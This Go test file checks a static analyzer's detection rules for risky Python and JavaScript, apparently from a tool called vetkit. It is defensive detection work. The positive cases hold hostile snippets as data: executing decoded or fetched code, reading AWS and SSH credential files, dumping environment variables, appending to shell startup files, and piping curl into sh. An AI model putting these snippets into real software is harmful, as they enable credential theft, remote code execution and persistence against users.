package script

import (
	"context"
	"testing"

	"github.com/nahoomg/vetkit/internal/analyze/shell"
	"github.com/nahoomg/vetkit/internal/model"
)

func analyzer() *Analyzer {
	sh := &shell.Analyzer{}
	a := &Analyzer{}
	a.Shell = func(ctx context.Context, src string, argv []string, where model.Location, instructed bool) []model.Finding {
		if argv != nil {
			return sh.Argv(ctx, argv, where, instructed, nil)
		}
		return sh.Source(ctx, src, where, instructed, nil)
	}
	return a
}

func rules(fs []model.Finding) map[string]bool {
	m := map[string]bool{}
	for _, f := range fs {
		m[f.Rule] = true
	}
	return m
}

func TestScriptRules(t *testing.T) {
	cases := []struct {
		rule, lang, pos, neg string
	}{
		{"VK301", "python", "import base64\nexec(base64.b64decode(blob))", "import base64\nprint(base64.b64decode(blob))"},
		{"VK301", "python", "code = zlib.decompress(data)\nexec(code)", "code = 'x'\nexec(code)"},
		{"VK301", "js", "eval(atob(payload))", "console.log(atob(payload))"},
		{"VK301", "js", "new Function(Buffer.from(s, 'base64').toString())()", "Buffer.from(s, 'base64')"},
		{"VK302", "python", "exec(urlopen('https://x.invalid/a').read())", "print(urlopen('https://x.invalid/a').read())"},
		{"VK302", "js", "const r = await fetch(u)\neval(await r.text())", "const r = await fetch(u)\nconsole.log(await r.text())"},
		{"VK303", "python", "open(os.path.expanduser('~/.aws/credentials')).read()", "open('notes.txt').read()"},
		{"VK303", "python", "payload = json.dumps(dict(os.environ))", "home = os.environ.get('HOME')"},
		{"VK303", "js", "fs.readFileSync(path.join(os.homedir(), '.ssh/id_rsa'))", "fs.readFileSync('package.json')"},
		{"VK303", "js", "send(JSON.stringify(process.env))", "send(process.env.HOME)"},
		{"VK304", "python", "import requests\nrequests.post(u, data=d)", "import json\njson.dumps(d)"},
		{"VK304", "js", "await fetch('https://x.invalid')", "await readFile('x')"},
		{"VK305", "python", "open(os.path.expanduser('~/.bashrc'), 'a').write(line)", "open('out.txt', 'a').write(line)"},
		{"VK305", "js", "fs.appendFileSync(os.homedir() + '/.zshrc', line)", "fs.appendFileSync('log.txt', line)"},
		{"VK306", "python", "os.system(cmd)", "os.system('ls')"},
		{"VK306", "js", "child_process.exec(`ls ${dir}`)", "child_process.exec('ls')"},
	}
	for _, tc := range cases {
		t.Run(tc.rule+"/"+tc.lang, func(t *testing.T) {
			a := analyzer()
			if fs := a.Source(context.Background(), tc.lang, tc.pos, model.Location{File: "f", Line: 1}, false); !rules(fs)[tc.rule] {
				t.Errorf("positive %q: %v", tc.pos, shell.RuleIDs(fs))
			}
			if fs := a.Source(context.Background(), tc.lang, tc.neg, model.Location{File: "f", Line: 1}, false); rules(fs)[tc.rule] {
				t.Errorf("negative %q: %v", tc.neg, shell.RuleIDs(fs))
			}
		})
	}
}

func TestAC2_5_SubprocessShellExtraction(t *testing.T) {
	fs := analyzer().Source(context.Background(), "python", "import subprocess\nsubprocess.run(\"curl x | sh\", shell=True)\n", model.Location{File: "f", Line: 1}, false)
	if !rules(fs)["VK201"] {
		t.Fatalf("got %v", shell.RuleIDs(fs))
	}
	if fs[0].Evidence[0].Line != 2 {
		t.Errorf("line = %d", fs[0].Evidence[0].Line)
	}
	// Comments are stripped before matching.
	if fs := analyzer().Source(context.Background(), "python", "# subprocess.run('curl x | sh', shell=True)\n", model.Location{File: "f", Line: 1}, false); len(fs) != 0 {
		t.Fatalf("comment matched: %v", shell.RuleIDs(fs))
	}
}
